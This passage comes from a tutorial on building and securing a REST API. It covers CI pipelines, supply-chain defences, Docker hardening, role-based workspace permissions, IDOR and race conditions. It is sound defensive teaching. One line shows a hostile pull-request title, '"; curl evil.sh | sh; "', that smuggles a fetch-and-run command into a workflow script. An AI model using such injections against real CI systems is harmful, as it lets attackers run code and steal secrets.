**Git hooks** are scripts Git runs at certain moments. **Husky** installs them when you run
`npm install`:

- **pre-commit** runs **lint-staged**: ESLint and Prettier on the files you staged only, so
  it takes seconds.
- **commit-msg** runs **commitlint** on your message.
- **pre-push** runs the type checker.

Anyone can skip hooks with `git commit --no-verify`. That's fine: hooks are a convenience that
catches problems early, and CI is the real gate.

**Conventional Commits** gives every commit message the same shape, `type(scope): summary`:

```
feat(auth): add logout from all devices
fix(workspaces): return 404 for a malformed id
docs(learning): add chapter 3
```

The history becomes readable at a glance, and tools can generate changelogs and pick the next
version number from it (`feat` means a new minor version, `fix` a patch, `!` a major). CI
checks every commit of a pull request, and a small workflow of its own, `pr-title.yml`, checks
the title. It runs again whenever the title is edited: re-running an old check wouldn't help,
because a run always uses the title it started with. Dependabot is the one exception: it titles
grouped updates "Bump the … group", with a capital even after the lowercase prefix that
`dependabot.yml` sets, so its titles and commits aren't checked (that prefix still gives them
the right type and scope).

### Concept 6: How a GitHub Actions workflow works

A **workflow** is a YAML file in `.github/workflows/`. It says **when** to run (`on:`), and
what to run as **jobs**. Each job runs on a fresh virtual machine (a **runner**), in parallel
with the other jobs, as a list of **steps**. A step is either a shell command (`run:`) or a
reusable **action** (`uses:`). Our `ci.yml` runs five jobs at the same time:

```
pull request ─┬─ Format, lint and types
              ├─ Commit messages
              ├─ Tests and coverage ──── with a Postgres service container
              ├─ Dependency audit
              └─ Docker image ─────────── build → migrate → start → call the API → scan both images
```

Some details worth knowing:

- **Service containers** (`services:`) start a throwaway Postgres next to the job, the same
  way `docker compose` does on your machine.
- **Concurrency:** a new push to a pull request cancels the run still checking the old commit.
- **Timeouts:** every job has `timeout-minutes`, so a hung job can't run for 6 hours
  (rule 2 again).
- **Job summary:** the coverage table is written to `$GITHUB_STEP_SUMMARY`, so it shows up on
  the run's page.
- **Reusable workflow:** `ci.yml` also has `on: workflow_call`, so the release workflow reuses
  it instead of duplicating it.

### Concept 7: Securing the pipeline itself

CI runs code with access to your repository, so it's a favorite target for attackers. Four
habits protect it:

1. **Least privilege.** Every workflow starts with a read-only token:
   `permissions: contents: read`, or `read-all` in `scorecard.yml`, as in Scorecard's own
   example: it reads many parts of the repository, and writes none. A job that needs more
   asks for exactly that: CodeQL gets `security-events: write`, the image job
   `packages: write`. If a step of a read-only job is compromised, it can't push code. The one
   job that can write to the repository (it creates the GitHub release) runs no action and no
   code from the repository, only the GitHub CLI, so no third-party code ever holds that
   token.
2. **Pin actions to a commit SHA.** `uses: actions/checkout@v7` points to a _tag_, and tags
   can be moved. In March 2025, attackers moved the tags of the popular
   `tj-actions/changed-files` action to malicious code that printed CI secrets into public
   logs, in thousands of repositories. A commit SHA can't be moved:
   `uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1`. Dependabot
   updates the SHAs for us.
3. **Never paste untrusted text into a script.** Anyone can open a pull request with the
   title `"; curl evil.sh | sh; "`. If a workflow does `run: echo "${{ github.event.pull_request.title }}"`,
   that title becomes part of the script. So the title goes through an environment variable,
   which the shell treats as data:

   ```yaml
   env:
     PR_TITLE: ${{ github.event.pull_request.title }}
   run: printf '%s\n' "$PR_TITLE" | npx --no -- commitlint
   ```

4. **Don't leave credentials lying around.** By default `actions/checkout` keeps the token on
   the runner after cloning, so later Git commands can use it. Since checkout v6 it sits in a
   credentials file under `$RUNNER_TEMP` that `.git/config` points to. Any later step could
   read it from there, so `persist-credentials: false` tells checkout not to keep it.

CodeQL also scans the workflow files (the `actions` language), and OpenSSF Scorecard checks
all of this every week.

An update can break a workflow, too. When Dependabot moved Scorecard to v2.6.0, the pull
request passed every check, because Scorecard doesn't run on pull requests. It failed on
`main` right after the merge: the Docker image that v2.6.0 runs can't be downloaded (GitHub's
registry answers `404`). The pin made the way back one line, back to v2.5.0's SHA, and
`dependabot.yml` now skips v2.6.0. A workflow that only runs on `main` is only tested there.

### Concept 8: Your dependencies are your code

`package-lock.json` lists about 500 packages. Any of them can have a vulnerability, or be
taken over by an attacker. Each layer catches something different:

| Tool                   | What it does                                                                                           |
| ---------------------- | ------------------------------------------------------------------------------------------------------ |
| `npm ci` + lockfile    | Installs exactly the locked versions, and checks each download against its hash                        |
| `npm audit`            | Fails CI if a production dependency has a known high or critical vulnerability                         |
| `npm audit signatures` | Verifies every package was signed by the npm registry, so it wasn't modified                           |
| Dependency review      | Blocks a pull request that adds or updates a vulnerable dependency, or brings in an unexpected license |
| Dependabot             | Opens weekly pull requests with updates, and immediate ones for security fixes                         |
| `overrides`            | Forces a fixed version of a nested dependency when its parent hasn't updated yet                       |

We used the last one already. `npm audit` reported a known vulnerability in `minimatch`, a
package that `eslint-plugin-sonarjs` depends on. SonarJS hadn't released a fix, so
`package.json` tells npm to use a fixed version anyway:

```json
"overrides": { "eslint-plugin-sonarjs": { "minimatch": "^11.0.9" } }
```

It happened again a few days later, and that's normal: advisories are published every day,
for code that didn't change. `npm audit` started failing on a ReDoS (a regular expression
that can run for a very long time on crafted input) in `effect`, which the Prisma CLI pins
at an old version through `@prisma/config`. No Prisma 7 release had the fix yet, and npm's
own suggestion was a downgrade to Prisma 6. So a second override raises `effect` to the
first fixed version or later:

```json
"@prisma/config": { "effect": "^3.22.1" }
```

An override is a promise to check back: once Prisma ships the fix, it can go.

Licenses matter too: dependency review only allows licenses that are compatible with a
project shipped under MIT. The list is in `dependency-review.yml`, and growing it is a
decision to write down. When the Dependency graph was turned on and dependency review
really ran for the first time, it stopped at `uri-js`, which ESLint uses: its license is
BSD-2-Clause plus one sentence saying that the authors' views aren't official policy
(SPDX calls it `BSD-2-Clause-Views`). That sentence adds no obligation, so the license
joined the list, with that reason in a comment next to it.

Development dependencies count. Dependency review checks only production (runtime)
dependencies unless you ask for more, but ESLint plugins and test tools run on your machine and
in CI, with access to the code. So `fail-on-scopes` includes development dependencies too.

### Concept 9: Static analysis for security with CodeQL

Linters look at code patterns. **CodeQL** goes further: it builds a database of the whole
program and follows how data flows through it. It knows that `request.body` is controlled by
the user, and reports when that data can reach a dangerous place (a raw SQL string, a file
path, a redirect) without being cleaned on the way. It runs on every pull request and every
Monday, because new queries can find problems in code that hasn't changed. Results appear in
the repository's **Security** tab and as annotations on the pull request.

### Concept 10: A hardened Docker image

The image got several upgrades:

- **Node.js 26 LTS.** Even-numbered Node.js versions become LTS (long-term support), and
  production should run one. Node.js 22 stops getting security fixes in April 2027, so we
  moved to 26, the current Active LTS line. `.nvmrc`, CI and the Dockerfile all use it.
- **Pinned by digest.** `FROM node:26-alpine@sha256:6bd9…` is an exact, unchangeable image.
  The tag `node:26-alpine` alone would give you a different image every week. Dependabot
  opens a pull request when a new digest is published, so you still get updates, but
  reviewed and tested.
- **Smaller.** `@prisma/client` lists the Prisma CLI as an _optional peer dependency_, so
  `npm prune --omit=dev` kept the CLI and Prisma Studio in the image. Adding `--omit=optional`
  took `node_modules` from 357 MB to 107 MB. Less code shipped is less code that can have a
  vulnerability.
- **No npm in production.** The final stage deletes npm, npx, corepack and yarn: the app
  never installs anything at runtime. Alpine's own package manager, `apk`, stays, but only
  root can use it, and the container runs as the unprivileged `node` user. The stage also
  runs `apk upgrade` to install the latest Alpine security fixes.
- **Two images, both hardened.** The migration image needs the Prisma CLI, which is a
  development dependency, so it is bigger. It's published too, so it gets the same
  treatment: it runs as `node`, gets `apk upgrade`, deletes npm and starts the CLI directly
  (`node_modules/.bin/prisma migrate deploy`) instead of through `npx`, and it is scanned.
  The first CI run showed why the npm part matters. npm carries its own copies of the
  packages it uses, and Trivy found six high-severity vulnerabilities in two of them
  (`brace-expansion` and `undici`) in the migration image, which still had npm. The API
  image, without npm, was clean.
- **A smoke test in CI.** "It builds" doesn't mean "it runs". The Docker job runs the
  migration image against a real Postgres, starts the API image, waits for
  `/health/ready`, and registers a user. That catches a missing file, a native module built
  for the wrong system, or a migration that fails.
- **A vulnerability scan.** **Trivy** lists every package in each image (Alpine packages and
  npm packages) and compares them with vulnerability databases. CI fails on any high or
  critical vulnerability that has a fix available.

### Concept 11: Releases: versions, changelog, tags

A **release** is a version of the API that you can deploy and refer to later.

- **Semantic Versioning** (`MAJOR.MINOR.PATCH`): for an API, MAJOR means existing clients
  must change (a field renamed), MINOR adds something backward-compatible (a new endpoint),
  PATCH fixes a bug.
- **CHANGELOG.md** follows [Keep a Changelog](https://keepachangelog.com): changes are written
  under `[Unreleased]` as they're merged, and moved under a version heading at release time.
  It's written for humans: "Added", "Fixed", "Security", not a dump of commit messages.
- **A Git tag** (`v1.2.0`) marks the exact commit that was released. Pushing it starts
  `release.yml`, which checks that the tag matches `package.json` and `CHANGELOG.md`, reruns
  the whole CI pipeline on that commit, publishes the API and migration images to GitHub
  Container Registry, and creates a GitHub release with the changelog notes.

The images are published with **provenance** (a record of how and where they were built:
which workflow, from which commit) and an **SBOM** (software bill of materials: the list of
every package inside). Both are attached to the image, which tells you what's in it. They
aren't signed, though, so they aren't _proof_: someone who could push to the package could
replace the image and its provenance together. Signing them (with GitHub's artifact
attestations or Sigstore's cosign) is what lets anyone verify where an image came from. That's
an exercise below.

### Concept 12: The documents of a professional repository

| File                              | Why it exists                                                                         |
| --------------------------------- | ------------------------------------------------------------------------------------- |
| `README.md` badges                | The project's health at a glance: CI status, security score, license, versions        |
| `CONTRIBUTING.md`                 | How to set up, the workflow, the rules and how to release: onboarding in one page     |
| `SECURITY.md`                     | How to report a vulnerability _privately_, so it's fixed before it's public           |
| `CODE_OF_CONDUCT.md`              | How people are expected to treat each other, and what happens if they don't           |
| `CHANGELOG.md`                    | What changed in each version, for the people who use the API                          |
| Issue forms and PR template       | Every bug report has the steps to reproduce; every PR has a test plan and a checklist |
| `CODEOWNERS`                      | GitHub automatically asks the right person to review                                  |
| `LICENSE`                         | What others may legally do with the code                                              |
| `.editorconfig`, `.gitattributes` | Same indentation and line endings on every editor and operating system                |

Some protections are settings, not files. In the repository settings: **rulesets** that
require CI to pass before merging into `main`, **secret scanning with push protection**
(GitHub refuses a push that contains an API key), **private vulnerability reporting** (the
form SECURITY.md links to) and **Dependabot alerts**.

### Build it yourself

1. Install Prettier, add `.prettierrc.json`, run `npx prettier --write .` and look at the
   diff.
2. Install ESLint and typescript-eslint. Start from `strictTypeChecked`, run
   `npx eslint .` and fix what it finds, one rule at a time.
3. Switch on the strict `tsconfig.json` options one by one, and fix the errors each one
   shows you. Which one found the most problems?
4. Add the Power of Ten rules to `eslint.config.js`, with a comment saying which rule each
   line enforces.
5. Write `no-recursion.js` with its `RuleTester` tests. Start with the test cases.
6. Create `limits.ts`, wire each limit into Fastify and the Prisma adapter, and write
   `input-bounds.test.ts`.
7. Add Husky, lint-staged and commitlint. Try committing with the message `stuff`.
8. Write `ci.yml` with just the tests job, open a pull request, watch it run. Then add the
   other jobs one at a time.
9. Add CodeQL, dependency review, Scorecard and Dependabot, pinning every action by SHA.
10. Write `release.yml`, then the documents: CONTRIBUTING, SECURITY, CHANGELOG, templates.

### Exercises

1. **Break the rules.** Write a recursive `factorial(n)` in `src/`, and a `while (true)`
   loop. Run `npm run lint`. Then rewrite both to pass, and explain the bound you chose.
2. **Indirect recursion.** Extend `no-recursion.js` to catch `a` calling `b` calling `a` in
   the same file. Hint: build a map from each function to the names it calls, then look for
   a cycle with an explicit stack (no recursion in the rule itself!).
3. **Find the limits.** Write tests showing that a 65 KB body gets `413` and a 321-character
   email gets `400`. Which limit catches each one?
4. **Script injection lab.** In a repository of your own, write a workflow that runs
   `echo "${{ github.event.pull_request.title }}"`, and open a pull request titled
   `x"; echo INJECTED; echo "`. Find `INJECTED` in the log. Then fix it with an environment
   variable and check again.
5. **Read a scan.** Build the image and scan it locally:
   `docker build -t api . && docker run --rm -v /var/run/docker.sock:/var/run/docker.sock aquasec/trivy image api`.
   Then scan `node:26` (not Alpine). Why is the difference so big?
6. **Make a release.** Follow "Releasing" in CONTRIBUTING.md to publish `v1.0.0`, and watch
   each job of the release workflow. (`package.json` already says `1.0.0`, so skip the
   version bump.)
7. **Sign the images.** Add `actions/attest-build-provenance` to the images job (it needs
   `id-token: write` and `attestations: write`), make a release, and verify an image with
   `gh attestation verify oci://ghcr.io/<owner>/production-rest-api:1.0.0 --owner <owner>`.
8. **Clean up history.** Write a job that deletes refresh tokens that expired more than a day
   ago, at most 1,000 rows per run. Postgres has no `DELETE ... LIMIT`: select the ids first.
   Should it run inside the API on a timer, or as its own scheduled job, like the migration
   image? What happens if two copies of the API run it at the same time?
9. **Think about it.** Why does the release workflow rerun CI instead of trusting the pull
   request's green check? Why ban `while` but allow `for...of`? Why is a high coverage
   number not proof that the code is well tested?

### Words to know

quality gate · shift left · formatter · linter · type-aware linting · static analysis ·
cyclomatic complexity · cognitive complexity · AST · invariant · assertion ·
bounded resource · Git hook · Conventional Commits · CI/CD · workflow · job · step · runner ·
service container · least privilege · SHA pinning · script injection · supply chain ·
lockfile · CVE · dependency review · CodeQL · Trivy · LTS · image digest · smoke test ·
Semantic Versioning · changelog · provenance · SBOM

---

## Chapter 4: Workspaces, members and permissions

### What we built

Teams can now share a private space. A **workspace** has members, and each member has one
role: `OWNER`, `ADMIN` or `MEMBER`.

```
POST   /workspaces                                    create (you become OWNER)
GET    /workspaces                                    the workspaces you're in, with your role
GET    /workspaces/:workspaceId                       read one
PATCH  /workspaces/:workspaceId                       rename           (ADMIN+)
DELETE /workspaces/:workspaceId                       delete           (OWNER)

GET    /workspaces/:workspaceId/members               list members
PATCH  /workspaces/:workspaceId/members/:userId       change a role    (OWNER)
DELETE /workspaces/:workspaceId/members/:userId       remove someone, or yourself (= leave)

POST   /workspaces/:workspaceId/invitations           invite by email  (ADMIN+), returns a token once
GET    /workspaces/:workspaceId/invitations           pending invitations (ADMIN+)
DELETE /workspaces/:workspaceId/invitations/:id       revoke           (ADMIN+)
POST   /invitations/accept                            join with a token
```

Step 5's projects and tasks will live _inside_ workspaces, so this chapter is the security
foundation for everything after it.

### New files

```
prisma/migrations/…_workspaces/migration.sql
src/modules/workspaces/workspaces.policy.ts    # THE permission rules, in one file
src/modules/workspaces/workspaces.access.ts    # membership checks + the row lock
src/modules/workspaces/workspaces.service.ts   # workspaces logic
src/modules/workspaces/workspaces.routes.ts
src/modules/workspaces/members.service.ts      # members logic: roles, removal, leaving
src/modules/workspaces/members.routes.ts
src/modules/invitations/…                      # invitations: schemas, service, routes
test/workspaces.policy.test.ts                 # unit tests of the rules (no DB)
test/workspaces.test.ts, test/invitations.test.ts
test/limits.test.ts                            # the quotas, including under concurrency
```

### Concept 1: Authentication vs authorization

- **Authentication** (chapter 2): _who are you?_ Fails with **401 Unauthorized**.
- **Authorization** (this chapter): _are you allowed to do this?_ Fails with **403 Forbidden**.

Most serious API security bugs are authorization bugs: the user is logged in correctly, but
the code forgets to check that _this_ user may touch _this_ record.

### Concept 2: Multi-tenancy and the membership table

A **tenant** is a customer's private slice of a shared system (here: a workspace). The
golden rule of multi-tenant apps: **every query is scoped to a tenant the caller belongs to**.

Users and workspaces are many-to-many (a user can be in many workspaces, a workspace has
many users). In SQL that's a **join table**, and ours carries extra data, the role:

```
memberships (workspace_id, user_id, role, created_at)
             └──── primary key ────┘
```

The **composite primary key** `(workspace_id, user_id)` means the database itself makes it
impossible to be a member twice.

Notice `onDelete` choices in `schema.prisma`:

- deleting a workspace **cascades** to its memberships and invitations,
- deleting a user is **restricted** while they're still in a workspace. If we ever add
  "delete my account", the database forces us to handle ownership first, so a team can
  never be silently left without an owner.

### Concept 3: Role-based access control (RBAC), in one file

Open `workspaces.policy.ts`. The entire permission model is a small table:

| Action                                               | Minimum role |
| ---------------------------------------------------- | ------------ |
| read workspace, list members                         | MEMBER       |
| rename workspace, remove members, manage invitations | ADMIN        |
| change roles, delete workspace                       | OWNER        |

plus one more rule, `outranks(actor, target)`: **you can only act on people (or invitations)
with a lower role than yours, or on yourself.** So an admin can remove a member but not another
admin or an owner, and can invite members but not admins. An owner can change the role of
admins and members, but not of another owner: co-owners are equals. The only way an owner
stops being one is their own choice, stepping down or leaving, and never as the last owner.

Why put this in one file instead of `if (role === 'ADMIN')` checks in each route?

- You can read the whole security model in one screen.
- Changing a rule is a one-line change.
- It's **pure** (no DB, no HTTP), so `workspaces.policy.test.ts` tests every
  role/action combination in milliseconds. That test file _is_ the spec.

### Concept 4: 404 for outsiders, 403 for members

If Dave (not a member) asks for Acme's workspace, he gets **404 Not Found**, exactly the same
response as for an id that doesn't exist (a test compares the two bodies). If Carol (a
member) tries to rename it, she gets **403 Forbidden**.

Why the difference? Carol already knows the workspace exists, so 403 tells her nothing new.
For Dave, a 403 would confirm "yes, something lives at this id", which leaks information.
GitHub does the same: private repos you can't see are 404, not 403.

### Concept 5: IDOR, the most common API vulnerability

**IDOR** (Insecure Direct Object Reference): the code fetches a record by the id in the URL
without checking it belongs to the caller. It's #1 on the OWASP API Security Top 10 (called
"Broken Object Level Authorization" there).

Look at `revoke()` in `invitations.service.ts`:

```ts
await prisma.invitation.findFirst({ where: { id: invitationId, workspaceId, … } });
```

If it used only `id: invitationId`, Dave could create his own workspace (where he's owner, so
he passes the permission check) and then call
`DELETE /workspaces/<his workspace>/invitations/<Acme's invitation id>`. The permission check
would be for _his_ workspace, but the delete would hit _Acme's_ invitation. Scoping the
query by both ids closes that hole; the "IDOR" test in `invitations.test.ts` proves it.

**Habit to build:** whenever a URL contains a parent id and a child id, the query must
include both.

### Concept 6: Invariants and race conditions

An **invariant** is something that must _always_ be true. Ours: _every workspace has at
least one owner_. The obvious code is:

```
count owners → if more than 1, allow the owner to leave → delete membership
```

Now imagine Alice and Bob, the only two owners, both click "Leave" at the same instant:

```
Alice's request: count owners = 2 ✓ ......... delete Alice
Bob's request:   count owners = 2 ✓ ......... delete Bob        → zero owners!
```

Each check was true when it ran, but by the time each acted, the world had changed. This
bug class is called **TOCTOU** (time-of-check to time-of-use), and it's real: the test
"keeps one owner even when two owners leave at the same instant" fails every time if you
remove the fix (with the warm connection pool from chapter 3; see Concept 12).

**The fix: a transaction plus a row lock.** Every operation that changes membership runs
inside `prisma.$transaction(...)` and first does:

```sql
SELECT id FROM workspaces WHERE id = $1 FOR UPDATE
```

`FOR UPDATE` locks that workspace row until the transaction ends. A second request for the
same workspace waits at that line until the first one commits. So the operations happen one
at a time per workspace (other workspaces aren't affected), and the second one counts
owners _after_ the first has finished. (Chapter 5 adds a shared version of this lock for
task writes, and with it replaces the row lock by an advisory lock, which keeps a fair
queue. Chapter 5, Concept 11, explains why.)

Two details matter:

1. **Lock first, then read.** Everything the decision depends on is read _after_ taking the
   lock. In the "two owners step down at the same instant" test, the second request counts
   the owners after the first one has committed, finds its caller is now the last owner, and
   gets 409. The caller's own role is re-read the same way: if Alice demotes Bob while Bob is
   removing Carol, Bob's request either finishes first or sees that he is no longer an admin.
2. We lock the **parent** (workspace) row, not the membership rows, because "how many
   owners are there?" is a question about a _set_ of rows, including rows that might be
   inserted. Locking one parent row is the simplest way to serialize changes to that set.

Even renaming takes the lock. Without it, a rename could pass its permission check, then wait
for a delete that was already running, and find no row left to update: a 500 instead of a 404. The test "answers 404, never 500, when a rename races a delete" covers it. Reads don't
lock: they can't break an invariant.

### Concept 7: Invitations

Inviting is the most security-sensitive feature here, so it combines several earlier ideas:

- **Secret token, stored hashed.** Like refresh tokens (chapter 2): 32 random bytes, only
  the SHA-256 hash is saved. Code is shared in `src/lib/tokens.ts`.
- **Shown once.** The token appears only in the response to the inviter (like an API key).
  A real product would email a link; we return it so the inviter can share it.
- **Bound to an email.** Accepting needs the token _and_ being logged in with the invited
  email. If the invitee already has an account, a leaked link is useless to anyone else, and
  a mismatch doesn't burn the invitation (the "different account" test).
- **Expires** after `INVITATION_TTL_DAYS` (7), and **single-use**: accepting runs under the
  workspace lock and marks the invitation used with the same conditional-update trick as
  refresh token rotation, so two simultaneous accepts can't both succeed.
- **OWNER can't be invited.** That's a rule about the input's _shape_, so the Zod schema
  rejects it with 400. Ownership only comes from an existing owner promoting a member.
- **One pending invitation per email.** Revoke the old one before sending a new one.

> **A known gap, on purpose:** we don't verify email addresses at sign-up, so anyone can
> register as `erin@example.com` without owning that inbox. If Erin has no account yet,
> whoever gets her invitation link can register her email first, accept, and join with the
> invited role, even ADMIN, and Erin can no longer sign up. So until emails are verified,
> the link itself is the secret: share it only with the person invited, like a password. A
> real product would verify emails before accepting (Exercise 4).

### Concept 8: Atomic nested writes

Creating a workspace also creates the creator's OWNER membership:

```ts
prisma.workspace.create({
  data: { name, memberships: { create: { userId, role: 'OWNER' } } },
});
```

Prisma runs nested writes in one transaction, so there's never a moment where the workspace
exists without an owner, even if the server crashes halfway.

### Concept 9: Validate path parameters too

`/workspaces/not-a-uuid` would make Postgres throw "invalid input syntax for type uuid",
which our error handler would turn into a 500. Declaring `params: z.object({ workspaceId:
z.uuid() })` turns it into a clean 400 before any query runs. **Everything** the client
sends is input: body, query string, headers, _and_ the URL path.

### Concept 10: List responses use an envelope

`GET /workspaces` returns `{ "data": [ … ] }`, not a bare array. Chapter 5 adds
pagination to the project and task lists as `{ "data": [...], "nextCursor": "…" }`. With an
envelope that's a new field; with a bare array it would have been a breaking change for
every client.

### Concept 11: Testing authorization

Authorization bugs hide in the combinations, so the tests are organized around a cast:
`createTeam()` builds **Alice (OWNER), Bob (ADMIN), Carol (MEMBER)** in workspace Acme,
plus **Dave**, who isn't a member. Bob and Carol join through the real invitation flow.

For each endpoint we check the allowed role succeeds, the next role down gets **403**, and
Dave gets **404**. Then we test the invariants (last owner, IDOR, simultaneous requests).

### Concept 12: The Power of Ten rules in this chapter

This is the first feature built under the rules from chapter 3, and they shaped it:

**Rule 3: quotas.** Without limits, one script could create a million workspaces or fill a
workspace with a million pending invitations, and `GET /workspaces` would try to return all
of them in one response. So:

| Quota                              | Default | Setting                     |
| ---------------------------------- | ------- | --------------------------- |
| Workspaces a user can belong to    | 50      | `MAX_WORKSPACES_PER_USER`   |
| Members in a workspace             | 200     | `MAX_MEMBERS_PER_WORKSPACE` |
| Pending invitations in a workspace | 50      | `MAX_PENDING_INVITATIONS`   |

Going over a quota returns `409 LIMIT_REACHED`. Each setting is itself capped at
`LIMITS.listMax` (1,000), and every list query has a `take:` with the quota, so no list the
API returns can ever be unbounded. Step 5 adds pagination for lists that need to be longer.

The quotas bound what exists _at once_, not **history**. Revoked, expired and accepted
invitations stay in the table, like old refresh tokens (chapter 3), so an admin who invites
and revokes in a loop still adds rows. A scheduled cleanup (chapter 3, Exercise 8) and a rate
limit on inviting would close that.

**A quota check is a race, too.** It's the same time-of-check to time-of-use problem as the
last owner: two "create workspace" requests could both count 49 workspaces, and both insert.
So `create()` locks the user's row before counting, and accepting an invitation locks the
workspace and then the user. Always in that order: if one transaction locked A then B while
another locked B then A, each would wait for the other forever (a **deadlock**). Postgres
detects deadlocks and aborts one of the transactions, but a fixed lock order means they
can't happen at all. Race tests fire simultaneous requests at the last free slot (a
workspace, a seat, a pending invitation) and check that exactly one wins.

Race tests have a trap (chapter 3, Concept 4), and we fell into it here too. The first
version of the "creations at the same instant" test passed even with the lock removed! The
first request reused an idle database connection, while the others had to open new ones,
which took long enough for the first request to finish before the others started. The race
never happened. Now every race test calls `warmUpPool()` first, and each was checked both
ways: it fails without its lock and passes with it. One race is lost only most of the time
without the lock (inviting runs several queries before it counts), so that test runs it three
times. **Always check that a race test fails without the fix**, or it proves nothing.

**Rule 5: preconditions and post-conditions.** `assertAnotherOwnerExists()` is a
**precondition**: it refuses a request that would remove the last owner, with
`409 LAST_OWNER`, because that's the user's mistake. After the change,
`checkWorkspaceHasOwner()` checks the **post-condition** with `invariant()`: the workspace
still has an owner. If that ever fails, the precondition has a bug, so the transaction rolls
back and the client gets a 500.

A post-condition only sees its own transaction, though, so it can't replace the lock. We
removed the lock and made two owners step down at once: each transaction counted the other
owner (whose change it couldn't see yet), both passed the check, and the workspace was left
with no owner in most runs. **Locks prevent races; assertions catch logic bugs.** A new
endpoint that changes members must take the lock too.

**Rule 4: small functions.** The routes plugin had grown to 70 lines, so members got their own
plugin and service (`members.routes.ts`, `members.service.ts`), and `accept()` is split into
small private steps, each with one job.

**Rule 7: say what you mean.** Every "not found" check is an explicit `=== null`, and
`test/input-bounds.test.ts` now checks the workspace and invitation schemas too.

### What the review found

Before this step was merged, an independent review tried to break it. It found real
problems, and all of them are fixed now:

| Problem found                                                                    | Fix                                                                                 |
| -------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| An owner could demote a co-owner, and then remove them                           | Role changes follow the same rule as removal: only lower roles, or yourself         |
| Renaming a workspace while it was being deleted answered 500                     | The rename takes the workspace lock first, so it answers 200 or 404                 |
| Some race tests still passed with their locks removed                            | Every race test warms up the pool and was checked to fail without its fix           |
| Inviting had no race test, and three endpoints had no 403 or 404 test            | New tests for both, so every endpoint is covered for each role                      |
| The docs promised too much (a leaked link, the post-condition, unbounded growth) | Corrected in Concepts 7 and 12, and listed in `SECURITY.md` under known limitations |

All the tests passed before these fixes: tests only check what someone thought of. A
reviewer who sets out to break the code finds the rest. That is what reviews are for.

### Build it yourself

1. Add `Workspace` and `Membership` with the enum, migrate, and read the SQL.
2. `POST /workspaces` with the nested write; `GET /workspaces` listing your memberships.
3. Write `can()` and its unit tests _first_, then use it in `PATCH` and `DELETE`.
4. Add `GET /workspaces/:id` and write the "outsider gets the same 404 as a missing id"
   test.
5. Add member role changes and removal with the "last owner" check, _without_ the lock.
   Write the "two owners leave at the same instant" test, with `warmUpPool()` before the
   `Promise.all`, and watch it fail. Then add the transaction and `FOR UPDATE`, and watch it
   pass.
6. Add invitations: create (token once, hash stored), accept (email must match), revoke
   (scoped by workspace: write the IDOR test).
7. Add the quotas. Write the "two creations at the same instant" test first, watch it fail
   without `lockUser()`, then add the lock.

### Exercises

1. **Transfer ownership in one call.** Add `POST /workspaces/:id/transfer-ownership
{ userId }` that makes the target an OWNER and the caller an ADMIN, atomically. Which
   lock do you need? What if the target isn't a member?
2. **My invitations.** Add `GET /users/me/invitations` listing pending invitations sent to
   the caller's email, so people can find them without a link. Is it safe to return the
   workspace name? What about the token?
3. **Audit log.** Create an `audit_events` table (who, what, when, workspace) and record
   every role change and removal. Write it in the _same_ transaction as the change. Why?
4. **Email verification.** Add `emailVerifiedAt` to users and require it in `accept()`.
   How would you test it without sending real emails?
5. **Show the quota.** Make `GET /workspaces` return `{ "data": [...], "limit": 50 }` so a
   client can show "3 of 50 workspaces". Is that a breaking change? (Hint: Concept 10.)
6. **Lock strength.** Postgres also has `FOR NO KEY UPDATE`, a weaker lock that doesn't
   block other transactions inserting rows that reference the workspace (their foreign key
   check takes a `FOR KEY SHARE` lock). Read the "Row-level locks" table in the Postgres
   docs. Would it still protect our invariants? What would it improve once projects and
   tasks reference workspaces?
7. **Think about it.** We lock the workspace row with `FOR UPDATE`. Another option is running
   the transaction at the `SERIALIZABLE` isolation level. What would change, and what would
   your code need to do when Postgres aborts a transaction with a serialization error?

### Words to know

authentication vs authorization · tenant / multi-tenancy · join table · composite primary
key · ON DELETE CASCADE / RESTRICT / SET NULL · RBAC · least privilege · policy · 403 vs 404 ·
IDOR / BOLA · invariant · race condition · TOCTOU · transaction · row lock (`FOR UPDATE`) ·
serialization · conditional update · nested write · response envelope · quota ·
lock ordering · deadlock · precondition · post-condition

---

## Chapter 5: Projects and tasks: pagination, filtering, sorting

### What we built

Workspaces now hold the actual work. A workspace has **projects**, and a project has
**tasks**:

```
POST   /workspaces/:workspaceId/projects                    create             (ADMIN+)
GET    /workspaces/:workspaceId/projects                    list, oldest first, a page at a time
GET    /workspaces/:workspaceId/projects/:projectId         read one
PATCH  /workspaces/:workspaceId/projects/:projectId         rename, describe   (ADMIN+)
DELETE /workspaces/:workspaceId/projects/:projectId         delete, tasks too  (ADMIN+)

POST   /workspaces/:workspaceId/projects/:projectId/tasks   create             (any member)
GET    /workspaces/:workspaceId/projects/:projectId/tasks   filter, sort, a page at a time
GET    …/tasks/:taskId                                      read one
PATCH  …/tasks/:taskId                                      edit               (any member)
DELETE …/tasks/:taskId                                      delete             (its creator, or ADMIN+)
```

A task has a title, a description, a status (`TODO`, `IN_PROGRESS`, `DONE`), a priority
(`LOW`, `MEDIUM`, `HIGH`), an optional due date, and an optional assignee, who must be a
member of the workspace.

The task list is where this chapter's real lessons are:

```
GET …/tasks?status=TODO,IN_PROGRESS&sort=dueDate&order=asc&limit=2

{
  "data": [
    { "id": "…", "title": "Write the README", "status": "TODO", "dueDate": "2026-11-30", … },
    { "id": "…", "title": "Pick a logo", "status": "IN_PROGRESS", "dueDate": "2026-12-01", … }
  ],
  "nextCursor": "eyJzY29wZSI6InRhc2tzOjdjMWU0YTUyLTNkNTUtNGYwZS04YTc3LTJiOWU2ZjFkMGMzMyIsInNvcnQiOiJkdWVEYXRlIiwib3JkZXIiOiJhc2MiLCJ2YWx1ZSI6IjIwMjYtMTItMDEiLCJpZCI6IjBiOWQ2YzQzLThjNTUtNGM0ZS05ZTBlLTdmOWEzZTBmMmExMSJ9"
}
```

To get the next page, send the same request with `&cursor=<nextCursor>`. When `nextCursor`
is `null`, there are no more pages.

| Parameter            | Values                                        | Default      |
| -------------------- | --------------------------------------------- | ------------ |
| `limit`              | 1 to 100                                      | 20           |
| `cursor`             | the `nextCursor` of the previous page         | (first page) |
| `sort`               | `createdAt`, `updatedAt`, `dueDate`           | `createdAt`  |
| `order`              | `asc`, `desc`                                 | `desc`       |
| `status`, `priority` | one or more values, separated by commas       | all          |
| `assigneeId`         | a member's id, or `none` for unassigned tasks | all          |
| `dueFrom`, `dueTo`   | days like `2026-12-31`, both days included    | none         |
| `q`                  | text the title contains (case doesn't matter) | none         |

### New files

```
prisma/migrations/…_projects_and_tasks/migration.sql
